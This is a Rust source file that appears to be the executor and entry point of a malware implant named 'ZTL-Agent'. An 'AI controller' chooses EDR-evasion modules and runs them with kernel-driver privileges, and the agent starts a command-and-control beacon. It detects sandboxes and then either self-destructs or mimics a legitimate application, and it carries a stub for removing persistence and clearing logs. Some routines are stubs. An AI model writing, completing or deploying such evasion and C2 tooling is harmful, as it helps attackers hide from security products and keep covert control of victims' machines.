//! Agent executor - bridges AI controller decisions to module execution

use crate::agent::modules::{ModuleRegistry, EvasionModuleImpl};
use crate::agent::beacon::BeaconFactory;
use crate::ai::decisions::{AIDecision, EvasionModule};
use crate::controller::{ModuleExecutor, ExecutionResult, AIError};
use crate::features::vector::EnvironmentFeatures;
use crate::kernel::driver::KernelDriver;
use std::future::Future;
use std::pin::Pin;
use std::sync::Arc;
use async_trait::async_trait;

/// Main agent executor that implements ModuleExecutor trait
pub struct AgentExecutor {
    module_registry: ModuleRegistry,
    kernel_driver: Option<Arc<KernelDriver>>,
    beacon: Option<crate::agent::beacon::Beacon>,
}

impl AgentExecutor {
    pub fn new(kernel_driver: Option<KernelDriver>) -> Self {
        Self {
            module_registry: ModuleRegistry::new(),
            kernel_driver: kernel_driver.map(Arc::new),
            beacon: None,
        }
    }
    
    pub fn with_beacon(mut self, beacon: crate::agent::beacon::Beacon) -> Self {
        self.beacon = Some(beacon);
        self
    }
    
    /// Get module implementation for a given module type
    fn get_module(&self, module: EvasionModule) -> Option<&dyn EvasionModuleImpl> {
        self.module_registry.get(module)
    }
    
    /// Execute a module with full context
    async fn execute_module(
        &self,
        module: EvasionModule,
        env: &EnvironmentFeatures,
    ) -> ExecutionResult {
        let module_impl = match self.get_module(module) {
            Some(m) => m,
            None => return ExecutionResult::Error(format!("Module {:?} not implemented", module)),
        };
        
        // Check availability
        if !module_impl.is_available(env) {
            return ExecutionResult::Error(format!("Module {:?} not available on this platform", module));
        }
        
        // Check privileges
        let has_priv = match module_impl.required_privileges() {
            crate::agent::modules::PrivilegeLevel::User => true,
            crate::agent::modules::PrivilegeLevel::Admin => env.admin_privileges == 1,
            crate::agent::modules::PrivilegeLevel::System => env.admin_privileges == 1,
            crate::agent::modules::PrivilegeLevel::Kernel => env.admin_privileges == 1 && self.kernel_driver.is_some(),
        };
        
        if !has_priv {
            return ExecutionResult::Error(format!("Insufficient privileges for {:?}", module));
        }
        
        // Execute with kernel driver if available
        if let Some(driver) = &self.kernel_driver {
            module_impl.execute_with_kernel(env, driver).await
        } else {
            module_impl.execute(env).await
        }
    }
}

#[async_trait]
impl ModuleExecutor for AgentExecutor {
    async fn execute(&self, module: EvasionModule, env: &EnvironmentFeatures) -> ExecutionResult {
        self.execute_module(module, env).await
    }
    
    async fn execute_with_kernel(
        &self,
        module: EvasionModule,
        env: &EnvironmentFeatures,
        driver: &KernelDriver,
    ) -> ExecutionResult {
        // Use provided driver instead of stored one
        let module_impl = match self.get_module(module) {
            Some(m) => m,
            None => return ExecutionResult::Error(format!("Module {:?} not implemented", module)),
        };
        
        if !module_impl.is_available(env) {
            return ExecutionResult::Error(format!("Module {:?} not available", module));
        }
        
        module_impl.execute_with_kernel(env, driver).await
    }
    
    async fn execute_mimic_mode(&self) {
        // Mimic legitimate application behavior
        // - Run as normal system process
        // - No C2 communication
        // - Periodic benign activity
        println!("[agent] Entering mimic mode - behaving as legitimate application");
        
        loop {
            // Sleep for long period
            tokio::time::sleep(tokio::time::Duration::from_secs(3600)).await;
            
            // Perform benign activity (touch file, read registry, etc.)
            #[cfg(target_os = "linux")]
            {
                let _ = std::fs::read("/etc/passwd");
            }
            #[cfg(target_os = "windows")]
            {
                let _ = std::process::Command::new("cmd").args(&["/C", "echo"]).output();
            }
        }
    }
}

/// Agent main entry point
pub struct Agent {
    executor: AgentExecutor,
    ai_controller: crate::controller::AIController,
    env: EnvironmentFeatures,
    decision: AIDecision,
}

impl Agent {
    pub async fn initialize(license_key: [u8; 32]) -> Result<Self, Box<dyn std::error::Error>> {
        // Initialize AI controller
        let mut ai_controller = crate::controller::AIController::init(license_key);
        
        // Get environment and decision
        let env = ai_controller.environment().clone();
        let decision = ai_controller.decision().clone();
        
        // Initialize kernel driver
        let kernel_driver = Some(ai_controller.driver.clone());
        
        // Create executor
        let executor = AgentExecutor::new(kernel_driver);
        
        // Create beacon from AI decision
        let beacon = BeaconFactory::create_from_ai_decision(&env, &decision)?;
        let executor = executor.with_beacon(beacon);
        
        Ok(Self {
            executor,
            ai_controller,
            env,
            decision,
        })
    }
    
    pub async fn run(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        println!("[agent] Starting ZTL-Agent");
        println!("[agent] OS: {:?}, EDR: {:?}, Admin: {}", 
            self.env.os_type, self.env.edr_vendor, self.env.admin_privileges);
        println!("[agent] Primary evasion: {:?}", 
            self.decision.evasion_ranking.first().map(|(m, _)| m));
        println!("[agent] C2 Profile: {:?}", self.decision.c2_profile);
        
        // Check sandbox response
        match self.decision.sandbox_response {
            crate::ai::decisions::SandboxResponse::SelfDestructClean => {
                println!("[agent] Sandbox detected - self destructing");
                self.cleanup().await;
                return Ok(());
            }
            crate::ai::decisions::SandboxResponse::MimicLegitimate => {
                println!("[agent] High sandbox probability - entering mimic mode");
                self.executor.execute_mimic_mode().await;
                return Ok(());
            }
            _ => {}
        }
        
        // Start beacon in background
        let mut beacon = self.executor.beacon.take().unwrap();
        let beacon_handle = tokio::spawn(async move {
            if let Err(e) = beacon.run().await {
                eprintln!("[agent] Beacon error: {}", e);
            }
        });
        
        // Execute evasion sequence
        let result = self.ai_controller.execute_evasion_sequence(&self.executor).await;
        
        match result {
            Ok(module) => {
                println!("[agent] Evasion successful with {:?}", module);
            }
            Err(e) => {
                eprintln!("[agent] Evasion failed: {}", e);
            }
        }
        
        // Stop beacon
        beacon_handle.abort();
        
        Ok(())
    }
    
    async fn cleanup(&self) {
        // Remove persistence, clear logs, etc.
        println!("[agent] Cleaning up traces...");
    }
}

/// Run agent from command line
pub async fn run_agent(license_key: [u8; 32]) -> Result<(), Box<dyn std::error::Error>> {
    let mut agent = Agent::initialize(license_key).await?;
    agent.run().await
}